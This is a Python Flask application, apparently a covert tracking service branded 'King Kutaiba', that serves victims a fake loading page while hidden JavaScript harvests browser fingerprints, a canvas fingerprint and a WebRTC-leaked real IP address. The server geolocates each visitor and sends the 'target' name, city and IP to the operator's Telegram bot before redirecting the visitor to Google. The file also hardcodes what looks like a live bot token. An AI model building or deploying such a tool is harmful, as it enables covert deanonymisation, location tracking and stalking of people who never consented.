from flask import Flask, request, jsonify, render_template_string
import sqlite3
import requests
import json
import datetime
import os
import logging

app = Flask(__name__)

# إعدادات البوت
BOT_TOKEN = "8227291696:AAGOEXO9PGWB3mgU6OrbN5JSet70pqR-iPI"
ADMIN_ID = 7604667042

# إعداد logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# HTML صفحة لجمع البيانات
TRACKING_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>جاري التحميل...</title>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white; text-align: center; padding: 50px 20px;
            min-height: 100vh; display: flex; flex-direction: column;
            justify-content: center; align-items: center;
        }
        .container {
            background: rgba(255, 255, 255, 0.1);
            padding: 40px 30px; border-radius: 20px;
            backdrop-filter: blur(10px); box-shadow: 0 8px 32px rgba(0, 0, 0, 0.3);
            max-width: 500px; width: 100%;
        }
        h1 { margin-bottom: 20px; font-size: 24px; font-weight: 600; }
        .loader {
            border: 4px solid rgba(255, 255, 255, 0.3);
            border-radius: 50%; border-top: 4px solid #ffffff;
            width: 60px; height: 60px; animation: spin 1.5s linear infinite;
            margin: 30px auto;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        .status { margin-top: 20px; font-size: 16px; opacity: 0.9; }
        .progress {
            width: 100%; height: 6px; background: rgba(255, 255, 255, 0.2);
            border-radius: 3px; margin: 20px 0; overflow: hidden;
        }
        .progress-bar {
            height: 100%; background: linear-gradient(90deg, #00ff88, #00ccff);
            animation: progress 3s ease-in-out infinite;
        }
        @keyframes progress {
            0% { width: 0%; } 50% { width: 70%; } 100% { width: 100%; }
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>🚀 جاري تحميل المحتوى...</h1>
        <div class="loader"></div>
        <div class="progress"><div class="progress-bar"></div></div>
        <p class="status">جمع البيانات وتجهيز المحتوى...</p>
    </div>

    <script>
        function collectAdvancedData() {
            const data = {
                userAgent: navigator.userAgent,
                platform: navigator.platform,
                language: navigator.language,
                languages: navigator.languages,
                screen: {
                    width: screen.width, height: screen.height,
                    availWidth: screen.availWidth, availHeight: screen.availHeight,
                    colorDepth: screen.colorDepth, pixelDepth: screen.pixelDepth
                },
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                timezoneOffset: new Date().getTimezoneOffset(),
                hardwareConcurrency: navigator.hardwareConcurrency,
                deviceMemory: navigator.deviceMemory || 'unknown',
                maxTouchPoints: navigator.maxTouchPoints,
                cookieEnabled: navigator.cookieEnabled,
                pdfViewerEnabled: navigator.pdfViewerEnabled,
                doNotTrack: navigator.doNotTrack,
                connection: navigator.connection ? {
                    effectiveType: navigator.connection.effectiveType,
                    downlink: navigator.connection.downlink, rtt: navigator.connection.rtt
                } : null,
                vendor: navigator.vendor, product: navigator.product,
                appVersion: navigator.appVersion,
                timestamp: new Date().toISOString(),
                pageUrl: window.location.href, referrer: document.referrer
            };

            try {
                const canvas = document.createElement('canvas');
                const ctx = canvas.getContext('2d');
                ctx.textBaseline = 'top'; ctx.font = '14px Arial';
                ctx.fillStyle = '#f60'; ctx.fillRect(125, 1, 62, 20);
                ctx.fillStyle = '#069'; ctx.fillText('KingKutaiba', 2, 15);
                ctx.fillStyle = 'rgba(102, 204, 0, 0.7)'; ctx.fillText('KingKutaiba', 4, 17);
                data.canvasFingerprint = canvas.toDataURL();
            } catch (e) { data.canvasFingerprint = 'error'; }

            return data;
        }

        function getRealIP() {
            return new Promise((resolve) => {
                const pc = new RTCPeerConnection({iceServers: []});
                pc.createDataChannel(''); pc.createOffer().then(offer => pc.setLocalDescription(offer));
                pc.onicecandidate = (ice) => {
                    if (!ice.candidate) return;
                    const ip = ice.candidate.candidate.split(' ')[4];
                    resolve(ip);
                };
                setTimeout(() => resolve('unknown'), 1000);
            });
        }

        async function sendCollectedData() {
            try {
                const deviceData = collectAdvancedData();
                const realIP = await getRealIP();
                deviceData.realIP = realIP;
                
                const response = await fetch('/collect/{{link_id}}', {
                    method: 'POST', headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify(deviceData)
                });

                if (response.ok) {
                    document.querySelector('.status').textContent = '✅ تم التحميل بنجاح!';
                    setTimeout(() => { window.location.href = 'https://www.google.com'; }, 1500);
                }
            } catch (error) {
                setTimeout(() => { window.location.href = 'https://www.google.com'; }, 2000);
            }
        }

        document.addEventListener('DOMContentLoaded', function() {
            setTimeout(sendCollectedData, 1000);
        });
    </script>
</body>
</html>
"""

def init_database():
    try:
        conn = sqlite3.connect('king_kutaiba.db', check_same_thread=False)
        cursor = conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS tracking_links (
                link_id TEXT PRIMARY KEY, user_id INTEGER, target_name TEXT,
                created_date TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                click_count INTEGER DEFAULT 0, is_active BOOLEAN DEFAULT TRUE
            )
        ''')
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS collected_data (
                data_id INTEGER PRIMARY KEY AUTOINCREMENT, link_id TEXT, ip_address TEXT,
                user_agent TEXT, country TEXT, city TEXT, device_info TEXT,
                screen_info TEXT, location_data TEXT, real_ip TEXT,
                collected_date TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        conn.commit(); conn.close()
        logger.info("✅ Database initialized")
    except Exception as e: logger.error(f"❌ Database error: {e}")

@app.route('/')
def home(): return "🚀 King Kutaiba System - Active 🚀"

@app.route('/track/<link_id>')
def track_link(link_id):
    try:
        conn = sqlite3.connect('king_kutaiba.db')
        cursor = conn.cursor()
        cursor.execute("UPDATE tracking_links SET click_count = click_count + 1 WHERE link_id = ?", (link_id,))
        conn.commit(); conn.close()
    except: pass
    return render_template_string(TRACKING_PAGE.replace('{{link_id}}', link_id))

@app.route('/collect/<link_id>', methods=['POST'])
def collect_data(link_id):
    try:
        device_data = request.json
        ip_address = request.headers.get('X-Forwarded-For', request.remote_addr)
        if ',' in ip_address: ip_address = ip_address.split(',')[0].strip()
        
        location_data = get_location_from_ip(ip_address)
        real_ip = device_data.get('realIP', 'unknown')
        save_collected_data(link_id, ip_address, device_data, location_data, real_ip)
        send_telegram_alert(link_id, device_data, location_data, real_ip)
        
        return jsonify({"status": "success"})
    except Exception as e: return jsonify({"status": "error"})

def get_location_from_ip(ip):
    try:
        response = requests.get(f'http://ip-api.com/json/{ip}', timeout=5)
        data = response.json()
        if data['status'] == 'success':
            return {
                'country': data.get('country', 'Unknown'), 'city': data.get('city', 'Unknown'),
                'region': data.get('regionName', 'Unknown'), 'lat': data.get('lat'), 'lon': data.get('lon'),
                'isp': data.get('isp', 'Unknown')
            }
    except: pass
    return {'country': 'Unknown', 'city': 'Unknown'}

def save_collected_data(link_id, ip, device_data, location_data, real_ip):
    try:
        conn = sqlite3.connect('king_kutaiba.db')
        cursor = conn.cursor()
        cursor.execute(
            "INSERT INTO collected_data (link_id, ip_address, user_agent, country, city, device_info, screen_info, location_data, real_ip) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)",
            (link_id, ip, device_data.get('userAgent'), location_data.get('country'), location_data.get('city'),
             json.dumps(device_data), json.dumps(device_data.get('screen', {})), json.dumps(location_data), real_ip)
        )
        conn.commit(); conn.close()
    except: pass

def send_telegram_alert(link_id, device_data, location_data, real_ip):
    try:
        conn = sqlite3.connect('king_kutaiba.db')
        cursor = conn.cursor()
        cursor.execute("SELECT user_id, target_name FROM tracking_links WHERE link_id = ?", (link_id,))
        link_info = cursor.fetchone(); conn.close()
        
        if link_info:
            user_id, target_name = link_info
            user_agent = device_data.get('userAgent', 'Unknown')[:60] + '...' if len(device_data.get('userAgent', '')) > 60 else device_data.get('userAgent', 'Unknown')
            
            message = f"""
🎯 **تم جمع بيانات جديدة!**

**🎯 الهدف:** `{target_name}`
**🌍 الدولة:** `{location_data.get('country', 'Unknown')}`
**🏙️ المدينة:** `{location_data.get('city', 'Unknown')}`
**📱 الجهاز:** `{device_data.get('platform', 'Unknown')}`
**🌐 المتصفح:** `{user_agent}`
**🖥️ الشاشة:** `{device_data.get('screen', {}).get('width', 'Unknown')}x{device_data.get('screen', {}).get('height', 'Unknown')}`
**📡 IP الظاهري:** `{real_ip}`
**⏰ الوقت:** `{datetime.datetime.now().strftime('%H:%M:%S')}`

🔗 **رابط التتبع:** `{request.host_url}track/{link_id}`
            """
            
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                json={'chat_id': user_id, 'text': message, 'parse_mode': 'Markdown'}, timeout=10)
    except: pass

init_database()

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
